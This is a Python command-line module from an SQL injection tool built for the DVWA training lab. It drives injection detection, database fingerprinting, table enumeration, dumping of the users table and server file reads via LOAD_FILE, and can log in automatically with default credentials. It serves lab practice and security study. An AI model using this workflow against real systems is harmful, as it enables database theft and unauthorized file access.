"""命令行入口：检测 -> 确认漏洞 -> 利用（指纹/枚举/导出）。"""

from __future__ import annotations

import argparse
import json
import sys

from . import __version__
from .client import (
    DEFAULT_COOKIE,
    DEFAULT_TARGET,
    LEVELS,
    AuthError,
    Target,
    TargetError,
)
from .console import Console
from .detect import detect
from .extract import (
    Extractor,
    count_rows,
    count_tables,
    database_exists,
    describe_table,
    dump_table,
    gather_info,
    list_columns,
    list_databases,
    list_grantees,
    list_tables,
    normalize_name,
    read_file,
    schema_metadata,
)
from .payloads import is_safe_identifier

EXAMPLES = """\
示例:
  python sqli.py                                  # 依次测试 low / medium / high
  python sqli.py --level low                      # 只测低难度
  python sqli.py --level high --no-dump           # 只做检测，发现漏洞即停
  python sqli.py --dump-table users --max-rows 20 # 导出更多行
  python sqli.py --level low --read-file C:\\Windows\\win.ini  # 利用阶段附带文件读取
  python sqli.py --cookie "PHPSESSID=xxx; security=low" --auto-login
"""


def _setup_encoding() -> None:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")  # type: ignore[attr-defined]
        except Exception:
            pass


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="sqli.py",
        description="DVWA SQL 注入验证与数据提取工具（仅用于本地授权测试环境）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=EXAMPLES,
    )
    parser.add_argument("-t", "--target", default=DEFAULT_TARGET, help=f"注入点 URL，默认 {DEFAULT_TARGET}")
    parser.add_argument("-c", "--cookie", default=DEFAULT_COOKIE, help="登录 cookie，默认使用内置 PHPSESSID")
    parser.add_argument("-l", "--level", default="all", choices=list(LEVELS) + ["all"], help="安全级别，默认 all")
    parser.add_argument("--columns", type=int, default=None, help="手动指定查询列数（默认自动探测）")
    parser.add_argument(
        "--technique",
        default="auto",
        choices=["auto", "union", "boolean", "time"],
        help="注入手法，默认 auto（依次尝试 union/boolean/time）",
    )
    parser.add_argument("--sleep", type=float, default=5.0, help="时间盲注的 SLEEP 秒数，默认 5")
    parser.add_argument("--db", metavar="NAME", help="显式指定目标库名（默认用 DATABASE() 自动识别）")
    parser.add_argument("--read-file", metavar="PATH", help="利用阶段额外尝试 LOAD_FILE 读取服务器文件")
    parser.add_argument("--dump-table", action="append", metavar="TABLE", help="指定要导出的表，可重复")
    parser.add_argument("--no-dump", action="store_true", help="只做漏洞验证，不提取数据")
    parser.add_argument("--max-rows", type=int, default=10, help="每张表最多导出行数，默认 10")
    parser.add_argument("--timeout", type=float, default=15.0, help="请求超时秒数，默认 15")
    parser.add_argument("--delay", type=float, default=0.0, help="请求间隔秒数，默认 0")
    parser.add_argument("--json", dest="json_path", metavar="FILE", help="把结果写成 JSON 报告")
    parser.add_argument("--auto-login", action="store_true", help="cookie 失效时用用户名密码登录")
    parser.add_argument("--user", default="admin", help="自动登录用户名，默认 admin")
    parser.add_argument("--password", dest="password", default="password", help="自动登录密码，默认 password")
    parser.add_argument("--no-color", action="store_true", help="关闭彩色输出")
    parser.add_argument("-v", "--verbose", action="store_true", help="输出调试细节")
    return parser


def _acquire_session(target: Target, args, console: Console) -> None:
    try:
        target.check_session()
        console.ok("会话有效，已进入注入页面")
        return
    except AuthError as exc:
        if not args.auto_login:
            raise AuthError(f"{exc}（可加 --auto-login 用用户名密码登录）") from exc
        console.warn(f"{exc} -> 尝试自动登录 {args.user}/{args.password}")
    target.login(args.user, args.password)
    target.check_session()
    console.ok(f"自动登录成功，PHPSESSID={target.cookies.get('PHPSESSID')}")


def _print_dump(console: Console, table: str, columns: list[str], rows: list[dict[str, str]]) -> None:
    if not rows:
        console.warn(f"{table}: 没有导出到数据")
        return
    header = " | ".join(columns)
    console.write("      " + console.paint(header, "dim"))
    console.write("      " + console.paint("-" * max(len(header), 12), "dim"))
    for row in rows:
        cells = [str(row.get(name, "")) for name in columns]
        console.write("      " + " | ".join(cells))


def run_level(args, level: str, console: Console) -> dict:
    entry: dict = {"level": level, "vulnerable": False}
    target = Target(
        base_url=args.target,
        cookie=args.cookie,
        level=level,
        timeout=args.timeout,
        delay=args.delay,
        console=console,
    )
    console.kv("目标", target.base_url)
    console.kv("安全级别", level)
    _acquire_session(target, args, console)

    # ---- 阶段 1/4：注入检测 ------------------------------------------
    console.info("阶段 1/4 | 注入检测（报错 / UNION / 布尔 / 时间）")
    finding = detect(
        target,
        console,
        columns_hint=args.columns,
        technique=args.technique,
        sleep_seconds=args.sleep,
    )
    entry.update(
        {
            "vulnerable": finding.vulnerable,
            "technique": finding.technique or None,
            "columns": finding.columns,
            "evidence": finding.evidence,
            "requests": target.request_count,
        }
    )

    if not finding.vulnerable:
        console.err("未发现 SQL 注入 —— 流程在此结束（该级别可能是安全的）")
        return entry

    console.ok(f"发现 SQL 注入 -> {finding.technique_label}")
    for line in finding.evidence:
        console.kv("证据", line)
    console.kv("查询列数", str(finding.columns))

    if args.no_dump:
        console.warn("按 --no-dump 停在检测阶段，不进入下一步")
        return entry

    console.info("漏洞已确认 -> 自动进入利用阶段")

    assert finding.payloads is not None
    extractor = Extractor(
        target,
        finding.payloads,
        finding.technique,
        console,
        sleep_seconds=args.sleep,
    )

    # ---- 阶段 2/4：数据库指纹 ----------------------------------------
    console.info("阶段 2/4 | 数据库指纹与权限")
    info = gather_info(extractor)
    for key, value in info.items():
        console.kv(key, value)
    entry["info"] = info

    databases = list_databases(extractor)
    if databases:
        console.kv("全部数据库", ", ".join(databases))
    else:
        console.warn("未能枚举数据库列表")
    entry["databases"] = databases

    # 精确定位"当前库"：--db 指定 > DATABASE() > schemata 中的唯一库
    if args.db:
        database, reason = normalize_name(args.db), "--db 指定"
    else:
        database, reason = normalize_name(info.get("数据库名")), "DATABASE()"
        if not database and len(databases) == 1:
            database, reason = databases[0], "schemata 唯一库"

    confirmed: bool | None = None
    if database:
        confirmed = database_exists(extractor, database)
        if confirmed:
            mark = console.paint("✓ 库名已直查确认", "green")
        else:
            mark = console.paint("✗ 库名不存在，建议用 --db 指定", "yellow")
            console.debug(f"databases 列表: {databases}")
        console.kv("目标库", f"{database}  [来源: {reason}] {mark}")
        for key, value in schema_metadata(extractor, database).items():
            console.kv("  " + key, value)
        table_total = count_tables(extractor, database)
        if table_total is not None:
            console.kv("  表数量", str(table_total))
    else:
        console.warn("未能确定当前库名，可用 --db 指定以提高精度")
    entry["database"] = database
    entry["database_confirmed"] = confirmed

    grantees = list_grantees(extractor)
    if grantees:
        console.kv("授权对象", ", ".join(grantees))
    entry["grantees"] = grantees

    # ---- 阶段 3/4：表与字段枚举 --------------------------------------
    console.info("阶段 3/4 | 表与字段枚举")
    tables = list_tables(extractor, database)
    if tables:
        console.kv("数据表", f"{len(tables)} 张: " + ", ".join(tables))
    else:
        console.warn("未枚举到表名")
    entry["tables"] = tables

    structure: dict[str, dict] = {}
    for table in tables:
        if not is_safe_identifier(table):
            console.warn(f"跳过非法表名: {table!r}")
            continue
        rows_count = count_rows(extractor, table, database)
        fields = describe_table(extractor, table, database)
        structure[table] = {"rows": rows_count, "fields": fields}
        summary = f"{len(fields)} 字段"
        if rows_count is not None:
            summary += f"，{rows_count} 行"
        console.write(
            "    " + console.paint(f"表 {table}", "bold", "cyan") + f"（{summary}）"
        )
        for field in fields:
            bits = [field.get("type") or "?"]
            if field.get("nullable") == "NO":
                bits.append("NOT NULL")
            if field.get("key"):
                bits.append(f"key={field['key']}")
            console.write(
                "      - "
                + console.paint(field.get("name") or "?", "white")
                + "  "
                + console.paint("  ".join(bits), "grey")
            )
    entry["structure"] = structure

    # ---- 阶段 4/4：数据导出 ------------------------------------------
    if args.dump_table:
        wanted = args.dump_table
    elif "users" in tables:
        wanted = ["users"]
    else:
        wanted = tables[:1]

    dumps: dict[str, dict] = {}
    if wanted:
        console.info("阶段 4/4 | 数据导出")
    for table in wanted:
        if not is_safe_identifier(table):
            console.warn(f"跳过非法表名: {table!r}")
            continue
        columns = list_columns(extractor, table, database)
        total = count_rows(extractor, table, database)
        console.info(f"导出表 {table}（列: {', '.join(columns) or '未知'}，行数: {total}）")
        rows = dump_table(extractor, table, columns, limit=args.max_rows, database=database)
        _print_dump(console, table, columns, rows)
        dumps[table] = {"columns": columns, "count": total, "rows": rows}
    entry["dumps"] = dumps

    if args.read_file:
        console.info(f"附加 | 尝试读取服务器文件 {args.read_file}")
        content = read_file(extractor, args.read_file)
        if content:
            console.ok("读取成功（前 300 字符）:")
            console.write("      " + content.replace("\n", "\n      "))
        else:
            console.warn("读取失败（可能缺少 FILE 权限或 secure_file_priv 限制）")
        entry["read_file"] = {"path": args.read_file, "content": content}

    entry["requests"] = target.request_count
    return entry


def main(argv: list[str] | None = None) -> int:
    _setup_encoding()
    args = build_parser().parse_args(argv)
    console = Console(color=False if args.no_color else None, verbose=args.verbose)
    console.banner(__version__)

    levels = list(LEVELS) if args.level == "all" else [args.level]
    report: dict = {"tool": "sqli_tool", "version": __version__, "target": args.target, "levels": {}}
    vulnerable_levels: list[str] = []

    for level in levels:
        console.section(f"安全级别: {level}")
        try:
            entry = run_level(args, level, console)
        except AuthError as exc:
            console.err(f"[{level}] 登录态问题: {exc}")
            report["levels"][level] = {"level": level, "vulnerable": False, "error": str(exc)}
            continue
        except TargetError as exc:
            console.err(f"[{level}] 请求失败: {exc}")
            report["levels"][level] = {"level": level, "vulnerable": False, "error": str(exc)}
            continue
        report["levels"][level] = entry
        if entry.get("vulnerable"):
            vulnerable_levels.append(level)

    console.section("汇总")
    for level in levels:
        entry = report["levels"].get(level, {})
        if entry.get("vulnerable"):
            console.write(
                "  " + console.paint("存在注入", "green") + f"  {level:<7}"
                f" 手法={entry.get('technique')}  列数={entry.get('columns')}"
                f"  请求={entry.get('requests')}"
            )
        elif entry.get("error"):
            console.write("  " + console.paint("出错    ", "red") + f"  {level:<7}  {entry['error']}")
        else:
            console.write("  " + console.paint("未发现  ", "yellow") + f"  {level:<7}")

    report["vulnerable_levels"] = vulnerable_levels
    if args.json_path:
        try:
            with open(args.json_path, "w", encoding="utf-8") as handle:
                json.dump(report, handle, ensure_ascii=False, indent=2)
            console.info(f"报告已写入 {args.json_path}")
        except OSError as exc:
            console.warn(f"写入报告失败: {exc}")

    if not vulnerable_levels:
        console.err("所有测试级别均未发现 SQL 注入")
        return 1
    console.ok(f"完成，存在注入的级别: {', '.join(vulnerable_levels)}")
    return 0


if __name__ == "__main__":  # pragma: no cover
    raise SystemExit(main())
